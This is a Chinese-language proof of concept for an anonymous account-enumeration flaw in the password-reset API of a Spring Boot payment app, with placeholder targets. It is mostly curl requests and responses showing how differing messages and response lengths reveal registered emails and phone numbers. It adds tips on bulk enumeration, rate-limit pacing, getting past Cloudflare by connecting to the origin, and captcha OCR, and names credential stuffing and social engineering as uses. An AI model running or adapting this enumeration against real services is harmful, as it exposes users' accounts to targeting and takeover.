# 目标：<TARGET>（letspay 系，/usernewapi 前缀 Spring Boot）
# 漏洞：找回密码流程对账号存在性/绑定状态给出差异化提示，构成匿名枚举 oracle

## 前置条件
- 无需账号、无需 Authorization
- 只用不可达测试地址（*.example.invalid），避免真实向第三方发送验证码/短信
- 本机有代理时建议 --http1.1 --noproxy '*' 直连，避免拿到 Cloudflare/代理页造成假阴性

## 步骤

### 1) 取一次性验证码 key + 算术题（第 1 步发码需要）
curl -sS --http1.1 'https://<TARGET>/usernewapi/common/getCaptcha/3'
# 200 {"code":200,"message":"操作成功","data":{"image":"data:image/png;base64,...","key":"<uuid>"}}
# 识别图片中的算术题结果作为 answer；key 一次性，每次请求都要重新 GET

### 2) 第 1 步：发码接口按 receipt 是否注册给出可区分文案
curl -sS --http1.1 -X POST 'https://<TARGET>/usernewapi/common/getEmailOrMobileCodeForResetPwd' \
  -H 'Content-Type: application/json' -H 'app-type: 1' \
  -d '{"key":"<uuid>","answer":"<算术结果>","updateType":"3","receipt":"x@example.invalid"}'
# 未注册：HTTP 200 | 46B | {"code":500,"message":"邮箱或手机号不存在","data":null}
# 已注册：走发码成功分支（文案/长度不同）
# 注意：每次都要换新 key，否则会得到验证码错误/过期，不能当"账号不存在"

### 3) 第 2 步：校验码接口完全不需要验证码（最适合批量）
curl -sS --http1.1 -X POST 'https://<TARGET>/usernewapi/common/checkEmailOrMobileCodeForResetPwd' \
  -H 'Content-Type: application/json' -H 'app-type: 1' \
  -d '{"updateType":"3","code":"000000","receipt":"x@example.invalid","password":"Aa123456!"}'
# 未注册 receipt：HTTP 200 | 52B | {"code":500,"message":"用户不存在","data":null}
# 空 receipt：    HTTP 200 | 70B | {"code":500,"message":"用户未绑定邮箱或手机号","data":null}
# code 是错的也没关系：存在性判断发生在验证码校验之前

### 4) 口径对照（证明存在性不应泄露）
curl -sS --http1.1 -X POST 'https://<TARGET>/usernewapi/user/getRegisterCode' \
  -H 'Content-Type: application/json' -H 'app-type: 1' \
  -d '{"receipt":"x@example.invalid"}'
# 注册侧对同样不存在的地址一律 200 {"code":200,"message":"操作成功","data":""}
# 说明：注册流程已做统一文案，重置流程漏了这层处理 → 属实现不一致导致的枚举面

## 判据
- 先各发一次两个不存在地址（x@/y@example.invalid）确认文案与响应长度稳定（46B / 52B / 70B），再批量
- 用 message + Content-Length 双条件判定；只看 HTTP 200 会把所有失败当"存在"
- 第 2 步无需验证码，最适合逐个邮箱/手机号批量；第 1 步需解算术题，适合抽样复核
- 成功路径（返回发码成功或校验通过）才是"已注册且已绑定"

## 常见失败原因
- 第 1 步报验证码错误/过期：key 一次性，必须同一次 GET 后立即使用
- 直接请求被 Cloudflare 拦：用 --http1.1，必要时直连源站/固定 UA
- 目标已修复：两条分支统一回同一句通用文案，或统一返回 200 + 空 data
- 触发限速：批量加 0.5–1s 间隔；对真实业务地址不要刷
- 参数名写成 email/phone：该实现字段名是 receipt，updateType=3 表示邮箱/手机号找回

## 影响
匿名判定任意邮箱/手机号是否注册、是否已绑定；可用于撞库前筛、定向社工与账号定位。
配合验证码 OCR 自动求解可将第 1 步也脚本化。